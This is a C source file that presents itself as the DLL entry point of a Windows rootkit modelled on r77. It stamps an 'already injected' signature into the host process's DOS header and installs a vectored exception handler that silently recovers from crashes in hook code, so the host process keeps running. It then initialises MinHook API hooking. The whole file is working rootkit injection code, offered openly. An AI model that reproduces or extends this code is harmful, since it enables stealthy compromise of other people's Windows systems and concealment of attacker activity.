/*
 * dllmain.c - Rootkit DLL entry point
 *
 * Initializes MinHook and installs all API hooks on DLL_PROCESS_ATTACH,
 * then tears them down on DLL_PROCESS_DETACH.
 *
 * r77-style "already injected" guard:
 *   On attach, we check a 2-byte signature at offset 40 in the host
 *   process's DOS header. If our signature (0x7270 = "rp" for rootkit-
 *   zerin) is already present, DllMain returns FALSE — signaling the
 *   injector that this process is already hooked. The injector then
 *   cleans up the remote allocation.
 *
 * A vectored exception handler (VEH) is installed to catch any access
 * violations within our hook code and prevent crashing the host process.
 */

#include <windows.h>
#include "MinHook.h"

/* Forward declarations (implemented in hooks.c) */
void InitializeHooks(void);
void UninitializeHooks(void);

/* --------------------------------------------------------------------------
 * Already-injected signature (r77-style DOS header stamp)
 *
 * The DOS header has reserved/unused fields starting at offset 0x28 (40).
 * We write a 2-byte magic value there on first injection. On subsequent
 * injection attempts, we detect it and bail out (return FALSE).
 *
 * This is the same technique r77 uses (R77_HEADER_OFFSET = 40).
 * -------------------------------------------------------------------------- */
#define ZERIN_RK_SIGNATURE   0x7270   /* "rp" — rootkit-zerin */
#define ZERIN_RK_HEADER_OFF  40       /* byte offset in DOS header */

/* VEH handler — catch access violations in our hooks */
static PVOID g_VehHandle = NULL;

/* DLL base and size, set during DLL_PROCESS_ATTACH */
static HMODULE g_DllModule = NULL;
static SIZE_T  g_DllSize   = 0;

static LONG CALLBACK VehHandler(PEXCEPTION_POINTERS info) {
    if (info->ExceptionRecord->ExceptionCode == EXCEPTION_ACCESS_VIOLATION && g_DllModule) {
        /* Check if the faulting address is within our DLL's code range.
         * If so, force-return from the faulting function to prevent
         * crashing the host process. */
        ULONG_PTR fault_addr = (ULONG_PTR)info->ExceptionRecord->ExceptionAddress;
        ULONG_PTR dll_base   = (ULONG_PTR)g_DllModule;

        if (fault_addr >= dll_base && fault_addr < dll_base + g_DllSize) {
            /* Validate stack pointer is readable before dereferencing to
             * avoid a secondary exception if the stack is corrupted */
            MEMORY_BASIC_INFORMATION mbi;
#ifdef _WIN64
            ULONG_PTR sp = info->ContextRecord->Rsp;
#else
            ULONG_PTR sp = info->ContextRecord->Esp;
#endif
            if (VirtualQuery((LPCVOID)sp, &mbi, sizeof(mbi)) < sizeof(mbi) ||
                mbi.State != MEM_COMMIT ||
                !(mbi.Protect & (PAGE_READONLY | PAGE_READWRITE |
                                 PAGE_EXECUTE_READ | PAGE_EXECUTE_READWRITE))) {
                return EXCEPTION_CONTINUE_SEARCH;
            }
#ifdef _WIN64
            info->ContextRecord->Rax = 0;
            info->ContextRecord->Rip = *(ULONG_PTR *)info->ContextRecord->Rsp;
            info->ContextRecord->Rsp += sizeof(ULONG_PTR);
#else
            info->ContextRecord->Eax = 0;
            info->ContextRecord->Eip = *(ULONG_PTR *)info->ContextRecord->Esp;
            info->ContextRecord->Esp += sizeof(ULONG_PTR);
#endif
            return EXCEPTION_CONTINUE_EXECUTION;
        }
    }
    return EXCEPTION_CONTINUE_SEARCH;
}

/* --------------------------------------------------------------------------
 * check_and_write_signature — r77-style double-injection guard
 *
 * Reads the 2-byte value at offset 40 of the host EXE's DOS header.
 * If it already matches ZERIN_RK_SIGNATURE, returns FALSE (already
 * injected). Otherwise writes the signature and returns TRUE.
 *
 * Uses double-check pattern (check → VirtualProtect → check again)
 * to mitigate race conditions from concurrent injection attempts.
 * -------------------------------------------------------------------------- */
static BOOL check_and_write_signature(void) {
    LPBYTE module = (LPBYTE)GetModuleHandleW(NULL);
    if (!module) return TRUE;  /* Can't check — proceed anyway */

    LPWORD sig_ptr = (LPWORD)&module[ZERIN_RK_HEADER_OFF];

    /* First check (before changing protection) */
    if (*sig_ptr == ZERIN_RK_SIGNATURE) {
        return FALSE;  /* Already injected */
    }

    /* Make the region writable */
    DWORD old_protect;
    if (!VirtualProtect(sig_ptr, sizeof(WORD), PAGE_READWRITE, &old_protect)) {
        return TRUE;  /* Can't write signature — proceed anyway, hooks will just stack */
    }

    /* Second check (after protection change) to mitigate race */
    if (*sig_ptr == ZERIN_RK_SIGNATURE) {
        VirtualProtect(sig_ptr, sizeof(WORD), old_protect, &old_protect);
        return FALSE;  /* Another thread beat us */
    }

    /* Write our signature */
    *sig_ptr = ZERIN_RK_SIGNATURE;

    /* Restore original protection */
    VirtualProtect(sig_ptr, sizeof(WORD), old_protect, &old_protect);

    return TRUE;  /* First injection — proceed */
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID reserved) {
    (void)reserved;

    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hModule);

        /* Check if this process is already injected (r77-style stamp) */
        if (!check_and_write_signature()) {
            return FALSE;  /* Already hooked — injector will see exit code 0 and clean up */
        }

        /* Cache DLL module base and size for VEH range checking */
        g_DllModule = hModule;
        {
            PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)hModule;
            if (dos->e_magic == IMAGE_DOS_SIGNATURE &&
                dos->e_lfanew >= (LONG)sizeof(IMAGE_DOS_HEADER) &&
                dos->e_lfanew < 0x10000000) {
                PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((LPBYTE)hModule + dos->e_lfanew);
                if (nt->Signature == IMAGE_NT_SIGNATURE)
                    g_DllSize = nt->OptionalHeader.SizeOfImage;
            }
            if (g_DllSize == 0) g_DllSize = 0x100000; /* 1MB fallback */
        }

        /* Install VEH as safety net */
        g_VehHandle = AddVectoredExceptionHandler(0, VehHandler);

        if (MH_Initialize() == MH_OK) {
            InitializeHooks();
        }
    } else if (reason == DLL_PROCESS_DETACH) {
        UninitializeHooks();
        MH_Uninitialize();

        if (g_VehHandle) {
            RemoveVectoredExceptionHandler(g_VehHandle);
            g_VehHandle = NULL;
        }
    }

    return TRUE;
}
